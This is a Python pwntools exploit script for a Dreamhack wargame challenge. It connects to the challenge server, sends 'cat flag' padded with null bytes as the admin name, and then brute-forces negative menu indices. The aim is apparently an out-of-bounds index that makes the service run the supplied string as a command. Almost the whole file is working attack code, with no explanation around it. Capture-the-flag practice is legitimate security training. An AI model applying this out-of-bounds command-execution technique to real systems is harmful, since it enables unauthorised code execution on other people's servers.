# https://dreamhack.io/wargame/challenges/11

from pwn import *
#context.log_level = 'DEBUG'


p = remote("host3.dreamhack.games", 21112)

def solve2(p):
    try:
        p.recvuntil(b'Admin name: ')
        p.sendline(b'cat flag' + b'\x00' * 7)
        p.recvuntil(b'What do you want?: ')
        p.sendline(b'-21')
        print(p.recvall())
    finally:
        p.close()
def solve(p):
    try:
        for i in range(1, 30):
            p = remote("host3.dreamhack.games", 21112)
            p.recvuntil(b'Admin name: ')
            p.sendline(b'cat flag' + b'\x00' * 7)
            p.recvuntil(b'What do you want?: ')
            #print(str(i).encode('utf-8'))
            #p.sendline(str(i).encode('utf-8'))
            print(b'-' + str(i).encode('utf-8'))
            p.sendline(b'-' + str(i).encode('utf-8'))
            #p.interactive()
            print(p.recvall())
    finally:
        p.close()

solve(p)
#solve2(p)


    

    
